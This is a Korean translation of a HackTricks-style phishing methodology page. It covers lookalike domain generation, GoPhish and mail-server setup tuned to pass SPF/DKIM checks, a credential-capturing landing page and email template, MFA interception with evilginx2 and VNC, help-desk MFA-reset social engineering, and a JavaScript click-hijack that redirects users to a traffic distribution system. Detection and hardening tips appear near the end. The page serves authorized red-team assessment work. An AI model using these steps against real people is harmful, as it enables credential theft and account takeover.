# <span class="translation-source-anchor" id="phishing-methodology"></span>피싱 방법론

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>방법론

1. 피해자 정찰
   1. **피해자 도메인**을 선택합니다.
   2. 기본적인 웹 열거를 수행해 피해자가 사용하는 **로그인 포털을 검색하고** , 어떤 포털을 **사칭할지** **결정합니다**.
   3. **OSINT**를 활용해 **이메일 주소를 찾습니다**.
2. 환경 준비
   1. 피싱 평가에 사용할 **도메인을 구매합니다**
   2. 이메일 서비스 관련 레코드(SPF, DMARC, DKIM, rDNS)를 **구성합니다**
   3. VPS에 **gophish**를 구성합니다
3. 캠페인 준비
   1. **이메일 템플릿**을 준비합니다
   2. 자격 증명을 탈취할 **웹 페이지**를 준비합니다
4. 캠페인을 시작합니다!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>비슷한 도메인 이름을 만들거나 신뢰할 수 있는 도메인을 구매합니다

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>도메인 이름 변형 기법

- **키워드**: 도메인 이름에 원래 도메인의 중요한 **키워드**가 **포함됩니다** (예: zelster.com-management.com).<sup>[[1]](#references)</sup>
- **하이픈이 포함된 하위 도메인**: 하위 도메인의 **점(.)을 하이픈(-)으로 바꿉니다** (예: www-zelster.com).
- **새 TLD**: 같은 도메인에 **새 TLD**를 사용합니다(예: zelster.org).
- **동형 문자**: 도메인 이름의 한 글자를 **비슷하게 생긴 글자**로 **바꿉니다** (예: zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **전치:** 도메인 이름에서 **두 글자의 순서를 바꿉니다** (예: zelsetr.com).
- **단수화/복수화**: 도메인 이름 끝에 “s”를 추가하거나 제거합니다(예: zeltsers.com).
- **생략**: 도메인 이름에서 글자 하나를 **제거합니다** (예: zelser.com).
- **반복:** 도메인 이름의 글자 하나를 **반복합니다** (예: zeltsser.com).
- **대체**: 호모글리프와 비슷하지만 눈에 덜 띕니다. 도메인 이름의 문자 하나를 원래 문자와 키보드에서 가까운 문자로 바꿉니다(예: zektser.com).
- **하위 도메인화**: 도메인 이름 안에 **점**을 넣습니다(예: ze.lster.com).
- **문자 삽입**: 도메인 이름에 **문자 하나를 삽입**합니다(예: zerltser.com).
- **점 누락**: 도메인 이름 뒤에 최상위 도메인을 붙입니다(예: zelstercom.com).

**자동화 도구**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**웹사이트**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>비트 플리핑

태양 플레어, 우주선 또는 하드웨어 오류와 같은 다양한 요인으로 인해 저장되거나 통신 중인 일부 비트가 자동으로 뒤집힐 **가능성이 있습니다** .

이 개념을 **DNS 요청에 적용하면**, **DNS 서버가 수신한 도메인**이 처음 요청한 도메인과 다를 수 있습니다.

예를 들어 도메인 "windows.com"의 비트 하나가 변경되면 "windnws.com"으로 바뀔 수 있습니다.

공격자는 피해자의 도메인과 유사한 여러 비트 플리핑 도메인을 등록해 이를 **악용할 수 있습니다** . 공격자는 정상 사용자를 자신의 인프라로 리디렉션하려 합니다.

자세한 내용은 [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)을 읽어 보세요.<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>신뢰할 수 있는 도메인 구매

[https://www.expireddomains.net/](https://www.expireddomains.net)에서 사용할 수 있는 만료된 도메인을 검색할 수 있습니다.\
구매하려는 만료 도메인의 **SEO가 이미 양호한지** 확인하려면 다음에서 해당 도메인의 분류를 검색해 볼 수 있습니다.

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>이메일 검색

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100% 무료)
- [https://phonebook.cz/](https://phonebook.cz) (100% 무료)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

유효한 이메일 주소를 **더 많이 찾아내거나** 이미 찾아낸 주소를 **검증하려면** , 피해자의 SMTP 서버를 대상으로 무차별 대입을 시도할 수 있는지 확인하면 됩니다. [이메일 주소를 검증하거나 찾아내는 방법 알아보기](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
또한 사용자가 메일에 액세스하기 위해 **웹 포털을 사용하는 경우**, **사용자 이름 무차별 대입** 공격에 취약한지 확인하고 가능하다면 해당 취약점을 악용할 수 있다는 점도 잊지 마세요.

## <span class="translation-source-anchor" id="configuring-gophish"></span>GoPhish 구성

### <span class="translation-source-anchor" id="installation"></span>설치

[https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)에서 다운로드할 수 있습니다

다운로드한 파일의 압축을 풀어 `/opt/gophish`에 넣고 `/opt/gophish/gophish`를 실행합니다.\
출력에 포트 3333의 관리자 사용자 비밀번호가 표시됩니다. 따라서 해당 포트에 접속해 표시된 인증 정보로 관리자 비밀번호를 변경합니다. 해당 포트를 로컬로 터널링해야 할 수도 있습니다:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>구성

**TLS 인증서 구성**

이 단계를 진행하기 전에 사용할 **도메인을 이미 구매**했어야 하며, 해당 도메인은 **gophish**를 구성하는 **VPS의 IP**를 **가리키도록** 설정되어 있어야 합니다.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**메일 구성**

다음 명령어로 설치를 시작합니다: `apt-get install postfix`

그런 다음 다음 파일에 도메인을 추가합니다:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

또한 `/etc/postfix/main.cf`에서 다음 변수를 변경합니다:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

마지막으로 **`/etc/hostname`** 및 **`/etc/mailname`** 파일을 도메인 이름에 맞게 수정하고 **VPS를 재시작합니다.**

이제 `mail.<domain>`가 VPS의 **IP 주소**를 가리키는 **DNS A 레코드**와 `mail.<domain>`를 가리키는 **DNS MX 레코드**를 만듭니다.

이제 이메일 전송을 테스트해 보겠습니다:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Gophish 구성**

gophish 실행을 중지하고 구성해 보겠습니다.\
`/opt/gophish/config.json`을 다음과 같이 수정합니다(https 사용에 유의하세요):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**gophish 서비스 구성**

gophish 서비스를 만들어 자동으로 시작하고 서비스로 관리하려면 다음 내용으로 `/etc/init.d/gophish` 파일을 만들면 됩니다:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

다음 명령을 실행해 서비스 구성을 마치고 확인합니다:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>메일 서버 및 도메인 구성

### <span class="translation-source-anchor" id="wait--be-legit"></span>기다리고, 정상적인 평판을 쌓으세요

도메인이 오래될수록 스팸으로 분류될 가능성이 낮아집니다. 따라서 피싱 평가를 진행하기 전에 가능한 한 오래 기다려야 합니다(최소 1주일). 또한 평판이 좋은 분야와 관련된 페이지를 게시하면 더 나은 평판을 얻을 수 있습니다.

일주일을 기다려야 하더라도 지금 모든 구성을 마칠 수 있다는 점에 유의하세요.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>역방향 DNS(rDNS) 레코드 구성

VPS의 IP 주소가 도메인 이름으로 확인되도록 rDNS(PTR) 레코드를 설정합니다.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>발신자 정책 프레임워크(SPF) 레코드

새 도메인에 대한 **SPF 레코드를 구성해야 합니다**. SPF 레코드가 무엇인지 모르겠다면 [**이 페이지를 읽어보세요**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

[https://www.spfwizard.net/](https://www.spfwizard.net)을 사용해 SPF 정책을 생성할 수 있습니다(VPS 머신의 IP를 사용하세요).

![피싱 도메인의 SPF 레코드 생성을 위한 SPF 마법사 양식](<../../images/image (1037).png>)

도메인 내 TXT 레코드에 다음 내용을 설정해야 합니다:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>도메인 기반 메시지 인증, 보고 및 준수(DMARC) 레코드

새 도메인에 대한 **DMARC 레코드를 구성해야 합니다**. DMARC 레코드가 무엇인지 모르겠다면 [**이 페이지를 읽어보세요**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

다음 내용을 사용해 호스트 이름 `_dmarc.<domain>`을 가리키는 새 DNS TXT 레코드를 만들어야 합니다:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>도메인키 식별 메일(DKIM)

새 도메인에 대한 **DKIM을 구성해야 합니다**. DKIM 레코드가 무엇인지 모르겠다면 [**이 페이지를 읽어보세요**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

이 튜토리얼은 다음을 기반으로 합니다: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> DKIM 키가 생성하는 두 B64 값을 연결해야 합니다:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>이메일 설정 점수 테스트하기

[https://www.mail-tester.com/](https://www.mail-tester.com)\
을 사용하면 됩니다. 페이지에 접속해 제공된 주소로 이메일을 보내기만 하세요:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

`check-auth@verifier.port25.com`으로 이메일을 보내 **이메일 설정을 확인**하고 **응답을 읽을** 수도 있습니다(이 경우 포트 **25**를 **열고** , 이메일을 root로 보내면 _/var/mail/root_ 파일에서 응답을 확인해야 합니다). ).\
모든 테스트를 통과했는지 확인하세요:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

또한 **직접 관리하는 Gmail 계정으로 메시지를 보낸** 뒤 Gmail 받은편지함에서 **이메일 헤더**를 확인할 수도 있습니다. `dkim=pass`가 `Authentication-Results` 헤더 필드에 있어야 합니다.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>Spamhouse 블랙리스트에서 삭제하기

[www.mail-tester.com](https://www.mail-tester.com)에서 도메인이 spamhouse에 의해 차단되고 있는지 확인할 수 있습니다. 도메인/IP 삭제를 요청하려면 다음을 방문하세요: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Microsoft 블랙리스트에서 삭제하기

​​[https://sender.office.com/](https://sender.office.com)에서 도메인/IP 삭제를 요청할 수 있습니다.

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>GoPhish 캠페인 생성 및 시작

### <span class="translation-source-anchor" id="sending-profile"></span>발신 프로필

- 발신 프로필을 식별할 **이름을 설정하세요**
- 피싱 이메일을 보낼 계정을 선택하세요. 제안: _noreply, support, servicedesk, salesforce..._
- 사용자 이름과 비밀번호는 비워 두어도 되지만, 반드시 Ignore Certificate Errors를 선택하세요.

![GoPhish 캠페인 생성 및 실행 - 발신 프로필: 사용자 이름과 비밀번호는 비워 두어도 되지만, 반드시 Ignore Certificate Errors를 선택하세요](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> 모든 것이 제대로 작동하는지 테스트하려면 "**테스트 이메일 보내기**" 기능을 사용하는 것이 좋습니다.\
> 테스트 과정에서 블랙리스트에 오르는 것을 방지하려면 **테스트 이메일을 10분 이메일 주소로 보내는 것**을 권장합니다.

### <span class="translation-source-anchor" id="email-template"></span>이메일 템플릿

- 템플릿을 식별할 수 있도록 **이름을 지정**합니다.
- 그런 다음 **제목**을 작성합니다(특이한 내용 말고, 일반 이메일에서 볼 법한 내용으로 작성하세요).
- "**추적 이미지 추가**"가 선택되어 있는지 확인합니다.
- **이메일 템플릿**을 작성합니다(다음 예시와 같이 변수를 사용할 수 있습니다).

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

**이메일의 신뢰도를 높이려면** 고객의 이메일에 포함된 서명을 사용하는 것이 좋습니다. 다음 방법을 참고하세요.

- **존재하지 않는 주소**로 이메일을 보내고, 회신에 서명이 포함되어 있는지 확인합니다.
- info@ex.com, press@ex.com, public@ex.com과 같은 **공개 이메일 주소**를 찾아 이메일을 보낸 뒤 회신을 기다립니다.
- **유효한 것으로 확인된 이메일 주소**로 연락해 회신을 기다립니다.

![발신 프로필 - 이메일 템플릿: 유효한 것으로 확인된 이메일 주소로 연락해 회신을 기다립니다](<../../images/image (80).png>)

> [!TIP]
> 이메일 템플릿에서는 **보낼 파일을 첨부**할 수도 있습니다. 특수하게 조작한 파일이나 문서를 사용해 NTLM 챌린지도 탈취하려면 [이 페이지를 읽어 보세요](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>랜딩 페이지

- **이름을 작성**합니다.
- 웹 페이지의 **HTML 코드를 작성**합니다. 웹 페이지를 **가져올** 수도 있습니다.
- **제출된 데이터 캡처**와 **비밀번호 캡처**를 선택합니다.
- **리디렉션**을 설정합니다.

![이메일 템플릿 - 랜딩 페이지: 제출된 데이터 캡처와 비밀번호 캡처를 선택합니다](<../../images/image (826).png>)

> [!TIP]
> 일반적으로 페이지의 HTML 코드를 수정하고 로컬에서(예를 들어 Apache 서버를 사용해) 테스트를 진행해야 합니다. **결과가 마음에 들 때까지** 조정한 뒤, 해당 HTML 코드를 입력란에 작성하세요.\
> HTML에서 **정적 리소스를 사용**해야 하는 경우(CSS 및 JS 파일 등), _**/opt/gophish/static/endpoint**_ 에 저장할 수 있습니다. 그런 다음 _**/static/\<filename>**_ 에서 해당 리소스에 액세스할 수 있습니다.

> [!TIP]
> 리디렉션의 경우, 사용자를 피해자의 정상적인 메인 웹 페이지로 **리디렉션**하거나, 예를 들어 _/static/migration.html_ 로 리디렉션할 수 있습니다. **로딩 휠을 표시하고 (**[**https://loading.io/**](https://loading.io)**) 5초 동안 기다린 다음 프로세스가 성공적으로 완료되었다고 안내합니다**.

### <span class="translation-source-anchor" id="users--groups"></span>사용자 및 그룹

- 이름 설정
- **데이터 가져오기** (예제에 사용할 템플릿을 이용하려면 각 사용자의 이름, 성, 이메일 주소가 필요합니다.)

![랜딩 페이지 - 사용자 및 그룹: 데이터 가져오기 (예제에 사용할 템플릿을 이용하려면 각 사용자의 이름, 성, 이메일 주소가 필요합니다.)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>캠페인

마지막으로 이름, 이메일 템플릿, 랜딩 페이지, URL, 발신 프로필, 그룹을 선택해 캠페인을 만듭니다. URL은 피해자에게 전송되는 링크입니다.

**발신 프로필을 사용하면 테스트 이메일을 보내 최종 피싱 이메일이 어떻게 보이는지 확인할 수 있습니다**:

![사용자 및 그룹 - 캠페인: 발신 프로필을 사용하면 테스트 이메일을 보내 최종 피싱 이메일이 어떻게 보이는지 확인할 수 있습니다](<../../images/image (192).png>)

모든 준비가 끝나면 캠페인을 시작하세요!

## <span class="translation-source-anchor" id="website-cloning"></span>웹사이트 복제

어떤 이유로든 웹사이트를 복제하려면 다음 페이지를 확인하세요:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>C2 게이트형 인증서 복구 유인책이 적용된 침해 사이트

정상 사이트에 삽입된 JavaScript는 워터링홀 유인책의 대상을 Windows 방문자와 지정된 호스트로 제한한 다음, 페이지를 교체하기 전에 운영자 엔드포인트에 폴링할 수 있습니다. 관찰된 흐름 중 하나에서는 `GET /image-check?t=<datetime>`를 통해 서버가 IP와 지리적 위치에 따라 방문자를 선택했습니다. **HTTP 200 응답이 오면 실제 페이지를 유지**하고, 응답이 없으면 현지화된 가짜 Chrome 인증서 경고로 페이지를 대체했습니다. 이는 브라우저 TLS 오류가 아니라 클라이언트 측 페이지 교체입니다. C2에 연결할 수 없는 경우가 유인책이므로, 검사가 실패해도 페이지가 그대로 유지되지는 않습니다.<sup>[[16]](#references)</sup>

경고의 **인증서 설치** 버튼은 JSON에 `window.location.href`를 담아 `POST /report-url` 요청을 보내고 MSI 다운로드를 시작했습니다. 그래도 설치 프로그램을 실행하려면 사용자의 조작이 필요했습니다. 실행 후 백도어는 `/register-ip`를 전송했고, 이후 해당 호스트를 다시 방문하면 서버가 정상 페이지 응답을 반환할 수 있었습니다. 세 가지 요청은 방문자 선택, 클릭, 실행을 구분합니다. 다운로드만으로는 설치 프로그램이 실행됐다고 입증할 수 없습니다.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>백도어가 포함된 문서 및 파일

일부 피싱 평가(주로 레드팀 평가)에서는 **일종의 백도어가 포함된 파일을 보내고 싶을 수 있습니다** (C2일 수도 있고, 인증을 유도하는 파일일 수도 있습니다).\
몇 가지 예를 보려면 다음 페이지를 확인하세요:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>MFA 피싱

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>프록시 MitM을 통한 방식

앞서 살펴본 공격은 실제 웹사이트를 가장해 사용자가 입력한 정보를 수집한다는 점에서 꽤 교묘합니다. 하지만 사용자가 올바른 비밀번호를 입력하지 않았거나 가장한 애플리케이션에 2FA가 설정되어 있다면, **이 정보만으로는 속은 사용자를 사칭할 수 없습니다**.

[**evilginx2**](https://github.com/kgretzky/evilginx2) 같은 도구가 유용합니다. [**CredSniper**](https://github.com/ustayready/CredSniper)와 [**muraena**](https://github.com/muraenateam/muraena)가 유용합니다. 이 도구를 사용하면 MitM 방식의 공격을 수행할 수 있습니다. 기본적으로 공격은 다음과 같은 방식으로 진행됩니다:

1. 실제 웹페이지의 로그인 양식을 **사칭합니다** .
2. 사용자가 **보내면** **자격 증명을** 가짜 페이지에 입력하고, 도구가 이를 실제 웹페이지로 전송해 **자격 증명이 유효한지 확인합니다**.
3. 계정에 **2FA**가 설정되어 있으면 MitM 페이지에서 이를 요청하며, **사용자가 입력하면** 도구가 실제 웹페이지로 전송합니다.
4. 사용자가 인증되면 공격자인 여러분은 도구가 MitM 공격을 수행하는 동안 이루어진 모든 상호작용에서 **자격 증명, 2FA 코드, 쿠키 및 모든 정보를 캡처하게 됩니다** .

### <span class="translation-source-anchor" id="via-vnc"></span>VNC를 통한 방식

원본과 똑같이 보이는 **악성 페이지로 피해자를 보내는** 대신, 실제 웹 페이지에 연결된 브라우저가 있는 **VNC 세션으로 피해자를 보내면** 어떨까요? 피해자가 하는 일을 확인하고, 비밀번호와 사용한 MFA, 쿠키 등을 탈취할 수 있습니다...\
[**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC)로 이를 수행할 수 있습니다.<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>탐지 여부 확인

물론 들켰는지 확인하는 가장 좋은 방법 중 하나는 **블랙리스트에서 도메인을 검색하는 것**입니다. 목록에 나타난다면 어떤 식으로든 해당 도메인이 의심스러운 것으로 탐지된 것입니다.\
도메인이 블랙리스트에 있는지 확인하는 간단한 방법은 [https://malwareworld.com/](https://malwareworld.com)을 이용하는 것입니다.

하지만 피해자가 **실제 환경에서 의심스러운 피싱 활동을 적극적으로 찾고 있는지** 확인하는 다른 방법도 있습니다. 자세한 내용은 다음을 참고하세요:


{{#ref}}
detecting-phising.md
{{#endref}}

피해자의 도메인과 이름이 매우 비슷한 도메인을 **구매하거나** , 자신이 관리하는 도메인의 **하위 도메인**에 피해자 도메인의 **키워드**를 **포함한** 인증서를 **발급할 수도 있습니다** . **피해자**가 해당 도메인과 **DNS 또는 HTTP 상호작용**을 하면, **의심스러운 도메인을 적극적으로 찾고 있다는 것**을 알 수 있으므로 은밀하게 행동해야 합니다.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>피싱 테스트 평가

[**Phishious** ](https://github.com/Rices/Phishious)를 사용해 이메일이 스팸 폴더에 들어갈지, 차단될지, 아니면 성공적으로 전달될지 평가하세요.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>집중형 계정 탈취(헬프 데스크를 통한 MFA 재설정)

현대의 침입 조직은 점점 더 이메일 유인책을 완전히 건너뛰고 MFA를 무력화하기 위해 **서비스 데스크 및 계정 복구 절차를 직접 표적으로 삼습니다** .  이 공격은 전적으로 "시스템에 기본 탑재된 도구를 활용하는" 방식입니다. 공격자가 유효한 자격 증명을 확보하면 기본 제공 관리자 도구를 사용해 이동하므로 악성코드가 필요하지 않습니다.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>공격 흐름
1. 피해자 정찰 
   * LinkedIn, 데이터 유출 자료, 공개 GitHub 등의 출처에서 개인 및 기업 관련 정보를 수집합니다.  
   * 임원, IT, 재무 담당자 등 가치가 높은 계정을 식별하고 비밀번호 및 MFA 재설정을 위한 **정확한 헬프 데스크 절차**를 파악합니다.
2. 실시간 사회공학  
   * 표적을 사칭해 전화, Teams 또는 채팅으로 헬프 데스크에 연락합니다(흔히 **발신자 ID를 스푸핑**하거나 **목소리를 복제**합니다).  
   * 사전에 수집한 개인 식별 정보를 제시해 지식 기반 인증을 통과합니다.  
   * 상담원이 **MFA 비밀 정보를 재설정**하거나 등록된 휴대전화 번호를 **SIM 스와핑**하도록 설득합니다.
3. 접근 직후 수행하는 작업(실제 사례에서는 60분 이내)  
   * 웹 SSO 포털을 통해 거점을 확보합니다.  
   * 기본 제공 도구를 사용해 AD / AzureAD를 열거합니다(바이너리 파일을 배포하지 않음):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * **WMI**, **PsExec** 또는 환경에서 이미 허용 목록에 등록된 정상 **RMM** 에이전트를 통한 측면 이동.

### <span class="translation-source-anchor" id="detection--mitigation"></span>탐지 및 완화
* 헬프 데스크의 계정 복구를 **권한이 필요한 작업**으로 취급하고, 추가 인증과 관리자 승인을 요구하세요.
* 다음 상황을 경고하도록 **ID 위협 탐지 및 대응(ITDR)** / **UEBA** 규칙을 배포하세요:  
  * MFA 방식이 변경된 후 새로운 기기 또는 위치에서 인증이 발생하는 경우.  
  * 동일한 주체의 권한이 즉시 상승하는 경우(사용자 → 관리자).  
* 헬프 데스크 통화를 녹음하고, 재설정 전에 반드시 **이미 등록된 번호로 회신 전화**를 걸도록 하세요.
* **JIT(Just-In-Time) / 권한 액세스**를 구현하여 재설정된 계정이 높은 권한의 토큰을 **자동으로** 상속하지 않도록 하세요.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>대규모 기만 공격 – SEO 포이즈닝 및 “ClickFix” 캠페인
일반적인 사이버 범죄 조직은 대규모 공격으로 고도의 표적 공격에 드는 비용을 상쇄하며, **검색 엔진과 광고 네트워크를 공격 전달 경로로 활용합니다**.<sup>[[6]](#references)</sup>

1. **SEO 포이즈닝 / 악성 광고**는 `chromium-update[.]site`와 같은 가짜 검색 결과를 검색 광고 상단에 노출합니다.
2. 피해자는 작은 **1단계 로더** (주로 JS/HTA/ISO)를 다운로드합니다. Unit 42가 확인한 예:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. 로더는 브라우저 쿠키와 자격 증명 데이터베이스를 유출한 다음 **스텔스 로더**를 가져옵니다. 이 로더는 *실시간으로* 다음 항목의 배포 여부를 결정합니다:
   * RAT(예: AsyncRAT, RustDesk)
   * 랜섬웨어 / 와이퍼
   * 지속성 구성 요소(레지스트리 Run 키 + 예약된 작업)

### <span class="translation-source-anchor" id="hardening-tips"></span>보안 강화 팁
* 최근 등록된 도메인을 차단하고, 이메일뿐 아니라 *검색 광고*에도 **고급 DNS / URL 필터링**을 적용하세요.
* 소프트웨어 설치를 서명된 MSI / 스토어 패키지로 제한하고, 정책을 통해 `HTA`, `ISO`, `VBS` 실행을 차단하세요.
* 브라우저가 설치 프로그램을 실행하는 자식 프로세스를 모니터링하세요:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* 1단계 로더가 자주 악용하는 LOLBin(예: `regsvr32`, `curl`, `mshta`)을 찾아내세요.

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>TDS로 연결되는 다운로드 버튼 클릭 가로채기
일부 가짜 소프트웨어 포털은 화면에 표시되는 다운로드 `href`가 **실제** GitHub/릴리스 URL을 가리키게 해 두지만, JavaScript로 사용자의 **첫 번째** 상호작용을 가로채 피해자를 대신 **트래픽 분배 시스템(TDS)** 연쇄 경로로 보냅니다.<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

주요 특징:
- 후크는 보통 `document`의 **캡처 단계** (`true`)에서 실행되므로 사이트 핸들러보다 먼저 동작합니다.
